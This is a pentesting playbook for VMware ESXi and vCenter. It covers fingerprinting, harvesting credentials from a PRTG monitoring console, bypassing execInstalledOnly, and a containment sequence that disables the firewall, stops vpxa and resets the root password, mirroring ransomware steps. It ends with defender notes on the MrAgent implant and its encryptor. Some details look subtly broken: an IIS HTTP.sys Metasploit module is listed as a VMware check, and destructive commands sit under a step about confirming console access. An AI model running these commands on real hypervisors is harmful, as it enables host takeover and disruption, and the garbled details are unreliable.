# VMware ESX / vCenter Pentesting Field Playbook

## Version and API namespace fingerprinting (unauthenticated)

**When to use:** First step against any vCenter or standalone ESX/ESXi endpoint — establishes product, API generation, and the exact build you must match to advisories before attempting anything else.

Preconditions: network reachability to TCP 443; the `/sdk` endpoint is exposed by default on vCenter (vSphere 4.0+) and ESXi with the vSphere API enabled.

1. Pull the supported vSphere API namespaces/versions.

```bash
curl -sk https://vcenter.target/sdk/vimServiceVersions.xml
```

2. Treat the presence and version range of the `vimServiceVersions.xml` response as the confirmation that the vSphere management API is exposed, not just a web UI.
3. Record the highest listed API version (e.g. vSphere 4.0+ endpoints) — later API generations change the enumeration targets below.
4. Cross-reference the exact build string (next technique) against current VMware/Broadcom advisories. Never assume a build is patched based on version alone.

## Anonymous SOAP AboutInfo retrieval (exact build without credentials)

**When to use:** When `/sdk/vimServiceVersions.xml` is available but you need the precise `build`, `productLineId`, and `apiType` to pick an exploit or match a CVE.

Preconditions: anonymous access to `/sdk/` allowed (default on ESXi/vCenter unless locked down).

1. Issue an anonymous `RetrieveServiceContent` SOAP call. The response `<about>` block carries `name`, `version`, `build`, `osType`, `productLineId`, `apiType`.
2. Interpret `apiType`:
   - `VirtualCenter` → vCenter Server (multi-host management plane).
   - `HostAgent` → standalone ESX/ESXi host.
3. Distinguish the two attack surfaces that follow from this field:
   - `VirtualCenter` → the host is reachable *through* vCenter (guest→host, API abuse, credential stores).
   - `HostAgent` → the host itself exposes the API; host-local attacks (exec restrictions, `esxcli`) may be directly reachable.

```bash
curl -sk https://vcenter.target/sdk/vimServiceVersions.xml
curl -sk https://vcenter.target/sdk/ -H 'Content-Type: text/xml' \
  --data '<RetrieveServiceContent xmlns="urn:vim25"/>' \
  | grep -oE '<(name|version|build|osType|productLineId|apiType)>[^<]*</[^>]*>'
```

## Metasploit fingerprinting modules

**When to use:** When you want a second, independent confirmation of the build and to check the known path-traversal/memory-dump exposure class in one pass.

Preconditions: Metasploit Framework installed; authenticated sessions optional for the ESX fingerprint scanner, required for most post-auth modules.

1. Fingerprint the ESX host service.

```
msf> use auxiliary/scanner/vmware/esx_fingerprint
```

2. Test the HTTP memory-dump exposure (patched on affected builds — treat a clean result as "not vulnerable", not "not scanned").

```
msf> use auxiliary/scanner/http/ms15_034_http_sys_memory_dump
```

3. If credentials surface later (see monitoring-credential technique), rerun the wider scanner set — authenticated modules expose host/VM inventory the anonymous API does not.

```
msf> use auxiliary/scanner/vmware/vmware_http_login
```

## Monitoring-console credential hunting (PRTG)

**When to use:** When a monitoring appliance is in scope, or when you already have network position where monitoring hosts are reachable but ESXi SSH is not. Monitoring credentials are a common bridge into the management plane.

Preconditions: authenticated access to the PRTG web interface (or read access to its configuration/backup).

1. Open the VMware/XenServer or VMware vSphere device **Credentials** settings for each monitored device.
2. Determine whether the credential is **inherited from a parent group** — inherited values frequently cover far more hosts than the device itself.
3. Extract the ESXi/vCenter username and password used for polling.
4. Test the credential against ESXi SSH/host management endpoints and against vCenter logins, host by host.
5. Determine the blast radius of password reuse: a credential accepted on several hosts extends the pivot to every host that accepts it.
6. Record precisely what access the credential yields — polling-only accounts may still permit limited management actions (inventory, power ops) even when console/SSH is refused. Monitoring access alone does **not** imply shell access; confirm separately.

## Bypassing the installed-binary execution restriction (execInstalledOnly)

**When to use:** When you have root on an ESXi console or SSH session and an uploaded binary refuses to run.

Symptom to expect: `Execution of non-installed file prevented` — **this is not a file-permission error**; `chmod +x` on the uploaded file does not defeat it. The file must be an *installed* binary per the runtime policy.

Preconditions and hard limits:
- Root on the ESXi host console or SSH session.
- The runtime option is consulted **only if the related kernel option is already disabled**. If the host enforces the kernel-level `execInstalledOnly` with Secure Boot and TPM-backed configuration protection, this path is closed regardless of the runtime setting.
- Verify both layers independently; do not assume success from the runtime toggle alone.

1. Inspect the runtime option.

```bash
esxcli system settings advanced list -o /User/execInstalledOnly
```

2. Inspect the kernel-level option and the configuration-protection state separately.

```bash
esxcli system settings kernel list -o execInstalledOnly
esxcli system settings encryption get
```

3. If the runtime option is enabled (`Int Value: 1`) **and** the kernel option is already disabled, disable the runtime restriction.

```bash
esxcli system settings advanced set -o /User/execInstalledOnly -i 0
```

4. Re-run the binary and confirm it starts. `Int Value: 0` means the runtime option is now disabled.
5. Record the pre- and post-change values for the report; this is a configuration change on a live host.

## Hypervisor reconnaissance from a console or SSH session

**When to use:** Immediately after obtaining command execution on the host — build the estate picture and identify the management plane before touching anything else.

Preconditions: root on the ESXi console or SSH.

1. Capture host identity and build metadata (feeds asset tracking and CVE applicability).

```bash
uname -a
```

2. Inventory adapters and MACs.

```bash
esxcli --formatter=csv network nic list
```

3. Inventory interface addressing.

```bash
esxcli --formatter=csv network ip interface ipv4 get
```

4. Record the datastore/VM inventory (`esxcli` storage and VM commands) to map which hosts are reachable and which datastores are shared — shared datastores widen the impact of a single host compromise.

## Management-plane isolation and credential rotation (authorized containment)

**When to use:** When you have explicit authorization to demonstrate management-plane impact — cutting vCenter's control of a host and taking over root credentials is a destructive, high-visibility action that can interrupt the estate.

Preconditions: root on the host; **scheduled maintenance window and client approval**; verified out-of-band console access before proceeding, since you will be removing the remote management channel.

1. Confirm out-of-band console access (IPMI/iDRAC/iLO/physical console) — do this first, never after step 2.

```bash
esxcli network firewall set --enabled false
/etc/init.d/vpxa stop
```

2. Note the impact: `vpxa` is the vCenter agent; stopping it severs vCenter's management of that host, and disabling the host firewall opens the host's network policy. Both are reversible but externally visible.

3. Rotate the root credential under your control.

```bash
passwd root
```

4. Record the change, restore the firewall and `vpxa` state afterwards, and re-enable monitoring of the host.

## Implant C2 instruction set — defender awareness

**When to use:** When triaging a compromised ESXi host and you need to interpret agent artifacts or a suspicious outbound beacon without interactive shell access. Also useful for building detection rules.

Context: lightweight hypervisor implants (publicly documented families such as "MrAgent") parse a compact instruction set from a C2 queue, which is enough to operate many compromised hypervisors without interactive shells. Their internals keep two mutex-protected JSON blobs (runtime config + status/telemetry) so concurrent threads (beacon + encryption worker) do not corrupt shared state.

| Instruction | Effect on the host | What to look for |
|---|---|---|
| Config | Overwrites local JSON config: target directories, execution delays/throttling — hot re-tasking without redeploying binaries. | Local JSON config files with directory/throttle keys, rewritten near implant binaries. |
| Info | Returns hypervisor build, IPs and adapter metadata gathered via `uname`/`esxcli` probes. | Beacons carrying `uname`/`esxcli` output. |
| Exec | Ransomware phase: change root credentials, stop `vpxa`, optionally schedule a reboot delay, then pull and execute the encryptor. | `passwd root`, `/etc/init.d/vpxa stop`, delayed reboot scheduling, inbound download+exec. |
| Run | Remote shell: writes C2-supplied commands to `./shmv`, `chmod +x`, executes. | Creation/execution of a relative-path `./shmv` in implant directories. |
| Remove | `rm -rf` for tool clean-up or destructive wiping. | Bulk deletes under implant paths. |
| Abort / Abort_f | Stops queued encryptions or kills running worker threads to pause post-reboot actions. | Worker threads exiting; queued job counters dropping to zero. |
| Quit | Terminates the agent and `rm -f`s its binary (self-removal). | Binary disappearing while the beacon stops. |
| Welcome | Abuse of `esxcli system welcomemesg set -m="text"` to display ransom notices in the console banner. | Modified `/etc/motd`/banner content on a host you never customized. |

1. Hunt for the implant directory, the `./shmv` dropper, and the agent's JSON config/telemetry files.
2. Extract the hard-coded C2 URI from the implant and block it at egress; the agent retries on any unreachable status, so the beacon stays live until operators push new instructions.
3. Note that samples are commonly padded with junk code to slow shallow static analysis — the core routines remain intact, so do not clear an implant purely because static triage looks noisy.

```bash
esxcli system welcomemesg set -m="test banner"
```

Use the banner command only as an authorized, clearly-marked test artifact on a host you own or with written approval; it is also the exact mechanism abused to display ransom notices.

## File-targeting matrix for virtualization-aware encryption (defense)

**When to use:** When building backup/DR coverage or writing detection rules for a virtualization-targeted encryptor. Knowing which extensions a family prioritizes tells you which backup tiers are actually at risk.

Preconditions: knowledge of your datastore layout and backup scope.

| Extension | Target | Why it matters |
|---|---|---|
| `vmdk`, `vmem`, `vmsd`, `vmsn`, `vswap` | VM disks, memory snapshots, swap backing files | Direct destruction of running and powered-off guest data. |
| `ova`, `ovf` | Portable VM appliance bundles/metadata | Exports and template libraries. |
| `vib` | ESXi installation bundles | Can block or derail remediation/patching after the fact. |
| `vbk`, `vbm` | Veeam VM backups + metadata | Sabotage of on-box restores — the recovery path itself. |

Observed operational quirks to detect and to compensate for:
- Every visited directory receives a "How To Restore Your Files.txt" drop before encryption, so ransom channels are advertised even on disconnected hosts. Alert on mass creation of that filename.
- Already-processed files are skipped when their names contain `.emario`, `.marion`, `.lmario`, `.nmario`, `.mmario`, `.wmario` — this prevents double encryption that would break the attacker's own decryptor.
- Encrypted payloads are renamed with a `*.mario`-style suffix (commonly `.emario`), verifiable remotely via console or datastore listings. Alert on extension churn matching `.*mario`.

## Encryption scheme evolution (threat-intel awareness)

**When to use:** When assessing whether a restored or quarantined VM image is likely recoverable, and when writing YARA/detection logic for this family. Purely analytical — no execution steps.

Known evolution from a linear single-key design to a sparse, multi-key design aimed at multi-hundred-gigabyte VMDKs:

| Change | Description | Defensive implication |
|---|---|---|
| Key schedule |32-byte primary key plus an independent 8-byte secondary key; data is transformed with the primary context then re-mixed with the secondary key before writes. | A single-key decryptor is insufficient; partial restores may remain unrecoverable. |
| Per-file headers | Metadata buffers track chunk maps and flags so the private decryptor can reconstruct the sparse layout. | Partial/damaged headers destroy reconstructability — protect header regions. |
| Dynamic chunking | Chunk size and offsets recomputed from file size instead of a fixed loop, with thresholds extended to ~8 GB to match modern VM images. | Restore tooling must handle variable chunk maps. |
| Sparse coverage | Only selected regions are touched, reducing runtime while still corrupting VMFS metadata, NTFS/EXT4 structures inside the guest, and backup indexes. | Checksums/spot-checks of whole files can be misleading; verify filesystem metadata explicitly. |
| Instrumentation | Per-chunk byte counts and totals (encrypted/skipped/failed) logged to stdout. | Affiliate telemetry during live intrusions — stdout artifacts can be recovered from the console/serial log. |

## Guest-to-host vector: VMware Tools service discovery (CWE-426 / CVE-2025-41244)

**When to use:** When you have code execution *inside a Linux guest* and the goal is guest-to-host escalation or filesystem impact through the host's guest integration services.

Preconditions: vulnerable VMware Tools build on the guest; the discovery/helper path must be trusted from the guest side (untrusted search path).

1. Identify the installed VMware Tools version on the guest and confirm it predates the fix for CVE-2025-41244.
2. Determine whether the affected service-discovery helper resolves executables from guest-controlled directories.
3. Verify the trust boundary: host-side helper invoked via the guest should not honor guest-writable paths.
4. On the host, review the corresponding helper's execution context and configuration-protection state.
5. Report the finding with the guest-side untrusted search path as the root cause (CWE-426), not merely "Tools is outdated".

## Consolidated verification checklist

| Check | Command / source | Notes |
|---|---|---|
| API namespaces exposed | `curl -sk https://vcenter.target/sdk/vimServiceVersions.xml` | Confirms vSphere API surface. |
| Exact build + apiType | anonymous `RetrieveServiceContent` via `/sdk/` | `VirtualCenter` vs `HostAgent` decides the surface. |
| Build known-vulnerable | build number vs VMware/Broadcom advisories | Do not rely on "latest" assumptions. |
| Monitoring credential scope | PRTG device Credentials + parent group inheritance | Confirms credential reuse blast radius. |
| Uploaded binary blocked | `Execution of non-installed file prevented` | Not a chmod problem. |
| Runtime exec policy | `esxcli system settings advanced list -o /User/execInstalledOnly` | `Int Value: 0` = runtime restriction disabled. |
| Kernel exec policy | `esxcli system settings kernel list -o execInstalledOnly` | If enforced, runtime toggle is irrelevant. |
| Config protection / Secure Boot | `esxcli system settings encryption get` | TPM-backed protection can close the path. |
| Host identity | `uname -a` | Build metadata. |
| NIC / IP inventory | `esxcli --formatter=csv network nic list`, `esxcli --formatter=csv network ip interface ipv4 get` | Asset map. |
| Management plane severed | `/etc/init.d/vpxa stop` | Destructive — needs approval and OOB console first. |
| Host firewall state | `esxcli network firewall set --enabled false` | Reversible but externally visible. |
| Root credential rotated | `passwd root` | Record for the client. |
| Ransom banner injected | `esxcli system welcomemesg set -m="..."` | Authorized test artifact only. |
| Dropper present | `./shmv` in implant directories | Remote-shell indicator. |
| Encryption extensions in use | datastore listing / audit | `vmdk`, `vmem`, `vmsd`, `vmsn`, `vswap`, `ova`, `ovf`, `vib`, `vbk`, `vbm`. |
| Ransom note dropped | mass `How To Restore Your Files.txt` creation | Appears even on disconnected hosts. |
| Double-encryption markers | filenames containing `.emario`/`.marion`/`.lmario`/`.nmario`/`.mmario`/`.wmario` | Skipped-by-design set. |
